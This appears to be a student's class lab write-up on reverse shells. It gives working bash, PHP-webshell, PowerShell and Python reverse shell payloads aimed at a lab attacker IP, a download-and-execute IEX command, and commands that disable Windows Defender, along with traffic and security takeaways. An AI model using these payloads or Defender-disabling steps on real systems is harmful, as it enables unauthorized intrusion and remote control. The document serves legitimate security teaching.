# Class Activity 8.2 – Reverse Shells
**Date:** March 24, 2026  
**Course:** SEC335  
**Author:** charles.batista@cyber.local

---

## What is a Reverse Shell?

A reverse shell occurs when the **target machine initiates a connection back to 
the attacker**, rather than the attacker connecting to the target. This is 
powerful because:

- Firewall **egress (outbound) rules** are almost always more permissive than 
  ingress (inbound) rules
- The target "calls home" to the attacker, bypassing most inbound firewall blocks
- It establishes a **command and control (C2) channel** over a common port

---

## Lab Environment

| Machine | IP | OS | Role |
|---|---|---|---|
| Kali (attacker) | 10.0.17.21 | Kali Linux | Attacker |
| sec335-rocky | 10.0.17.200 | Rocky Linux 8.5 | Target |
| Pippen | 10.0.17.3 | Linux | Target (web server) |
| Windows VM | 10.0.17.43 | Windows 10 | Target |

---

## Technique 1: Bash Reverse Shell (Rocky Linux)

### Concept
Bash has a built-in `/dev/tcp` pseudo-device that allows it to open TCP 
connections natively — no tools need to be installed or uploaded.

### Steps

**Step 1 — Start listener on Kali:**
```bash
nc -nlvp 4449
```

**Step 2 — SSH into Rocky:**
```bash
ssh charles.batista@cyber.local@10.0.17.200
```

**Step 3 — Run the bash reverse shell:**
```bash
/bin/bash -i >& /dev/tcp/10.0.17.21/4449 0>&1
```

**Command breakdown:**

| Part | Meaning |
|---|---|
| `/bin/bash -i` | Launch interactive bash shell |
| `>&` | Redirect stdout AND stderr |
| `/dev/tcp/10.0.17.21/4449` | Bash built-in TCP socket to attacker |
| `0>&1` | Redirect stdin to same socket (bidirectional) |

**Step 4 — Interact via nc session on Kali:**
```
connect to [10.0.17.21] from (UNKNOWN) [10.0.17.200] 48520
[charles.batista@sec335-rocky ~]$
```

### Traffic Analysis (Wireshark)
- Capture filter: `tcp port 4449`
- Follow TCP Stream shows **plaintext** bidirectional communication
- Red = attacker keystrokes, Blue = target output
- **Nothing is encrypted** — this is a critical detection point

---

## Technique 2: PHP Webshell → Reverse Shell (Pippen)

### Concept
A PHP backdoor (`simple-backdoor.php`) was already present on the web server.
It accepts commands via a `?cmd=` URL parameter and executes them as the web 
server user. We can use this to trigger a bash reverse shell back to Kali.

### Steps

**Step 1 — Start listener on Kali:**
```bash
nc -nlvp 4449
```

**Step 2 — Trigger reverse shell via curl:**
```bash
curl "http://10.0.17.3/upload/simple-backdoor.php?cmd=%2Fbin%2Fbash+-i+%3E%26+%2Fdev%2Ftcp%2F10.0.17.21%2F4449+0%3E%261"
```

**URL encoding reference:**

| Character | Encoded |
|---|---|
| `/` | `%2F` |
| `>` | `%3E` |
| `&` | `%26` |
| space | `+` |

**Decoded command the webshell executes:**
```bash
/bin/bash -i >& /dev/tcp/10.0.17.21/4449 0>&1
```

**Step 3 — Check nc listener:**
```
connect to [10.0.17.21] from (UNKNOWN) [10.0.17.3] 57390
bash: no job control in this shell
bash-4.2$ whoami
apache
```

### Key Observation
The shell runs as `apache` — the web server process user. This demonstrates 
that webshell access is limited to the permissions of the web server process.

---

## Technique 3: PowerShell Reverse Shell (Windows 10)

### Concept
PowerShell can create raw TCP socket connections using the .NET framework's 
`System.Net.Sockets.TCPClient` class. This creates a full interactive shell 
tunneled over TCP.

### Challenge: Windows Defender

Windows Defender detects and blocks the PowerShell reverse shell payload with:
```
This script contains malicious content and has been blocked by your 
antivirus software.
CategoryInfo: ParserError
FullyQualifiedErrorId: ScriptContainedMaliciousContent
```

### How to Disable Windows Defender

**Method 1 — PowerShell (recommended, must run as Administrator):**
```powershell
Set-MpPreference -DisableRealtimeMonitoring 1
```

**Method 2 — PowerShell alternative:**
```powershell
Set-MpPreference -DisableRealtimeMonitoring $true
```

**Method 3 — GUI:**
1. Start → Windows Security
2. Virus & threat protection
3. Manage settings
4. Toggle Real-time protection → **Off**

**Method 4 — Disable all Defender features via PowerShell:**
```powershell
Set-MpPreference -DisableRealtimeMonitoring 1
Set-MpPreference -DisableIOAVProtection 1
Set-MpPreference -DisableBehaviorMonitoring 1
Set-MpPreference -DisableBlockAtFirstSeen 1
```

### Steps

**Step 1 — Create the payload file on Kali:**
```bash
nano /tmp/shell.ps1
```

**Paste this into the file:**
```powershell
$client = New-Object System.Net.Sockets.TCPClient('10.0.17.21',4449);
$stream = $client.GetStream();
[byte[]]$bytes = 0..65535|%{0};
while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){
    $data= (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);
    $sendback = (iex $data 2>&1 | Out-String);
    $sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);
    $stream.Write($sendbyte,0,$sendbyte.Length);
    $stream.Flush()
};
$client.Close()
```

**Step 2 — Serve the file via HTTP on Kali:**
```bash
cd /tmp && python3 -m http.server 8080
```

**Step 3 — Start nc listener on Kali (new terminal):**
```bash
nc -nlvp 4449
```

**Step 4 — On Windows (after disabling Defender), download and execute:**
```powershell
IEX(New-Object Net.WebClient).DownloadString('http://10.0.17.21:8080/shell.ps1')
```

**Step 5 — Check nc listener:**
```
connect to [10.0.17.21] from (UNKNOWN) [10.0.17.43] 63605
PS C:\Windows\system32> whoami
desktop-64la2ve\charles
PS C:\Windows\system32>
```

### Why serve via HTTP instead of pasting directly?
Pasting the PowerShell command directly into cmd.exe causes quote 
interpretation errors and shell mangling. Serving it as a file and using 
`IEX` (Invoke-Expression) with `DownloadString` bypasses this entirely.

---

## Technique 4: Python3 Reverse Shell (Rocky Linux)

### Concept
Python's `socket` library allows raw TCP connections. Combined with `os.dup2` 
to redirect file descriptors, we can attach stdin/stdout/stderr to the socket, 
creating a full interactive shell.

### Steps

**Step 1 — Start listener on Kali:**
```bash
nc -nlvp 4449
```

**Step 2 — SSH into Rocky and run:**
```bash
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.17.21",4449));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'
```

**Command breakdown:**

| Part | Meaning |
|---|---|
| `import socket,subprocess,os` | Import required libraries |
| `socket.socket(AF_INET, SOCK_STREAM)` | Create TCP socket |
| `s.connect(("10.0.17.21",4449))` | Connect to attacker |
| `os.dup2(s.fileno(),0)` | Redirect stdin to socket |
| `os.dup2(s.fileno(),1)` | Redirect stdout to socket |
| `os.dup2(s.fileno(),2)` | Redirect stderr to socket |
| `subprocess.call(["/bin/bash","-i"])` | Launch interactive bash |

**Step 3 — Check nc listener and run id:**
```
connect to [10.0.17.21] from (UNKNOWN) [10.0.17.200] 48718
[charles.batista@sec335-rocky ~]$ id
uid=351400694(charles.batista@cyber.local) gid=351400513(domain 
users@cyber.local) groups=351400513(domain users@cyber.local)...
```

---

## Summary Comparison

| Technique | Target OS | Tool Used | User Obtained |
|---|---|---|---|
| Bash `/dev/tcp` | Linux (Rocky) | Built-in bash | charles.batista |
| PHP webshell | Linux (Pippen) | curl + PHP backdoor | apache |
| PowerShell TCPClient | Windows 10 | PowerShell .NET | desktop-64la2ve\charles |
| Python3 socket | Linux (Rocky) | Python3 built-in | charles.batista |

---

## Reflections

### What I found unclear at first
- **URL encoding** was confusing — `>` must be `%3E` or the shell interprets 
  it locally before curl sends it
- Pasting long PowerShell commands directly into cmd.exe always broke due to 
  quote handling — serving via HTTP was the solution
- The difference between running commands **inside** a reverse shell vs in a 
  fresh terminal caused confusion early on

### Key Security Takeaways
- Egress filtering is just as important as ingress filtering
- Plaintext reverse shells are trivially visible to anyone capturing traffic
- Windows Defender is effective but can be disabled by a local admin — 
  endpoint protection needs to be paired with centralized monitoring
- Web servers running as privileged users amplify the impact of webshell 
  compromises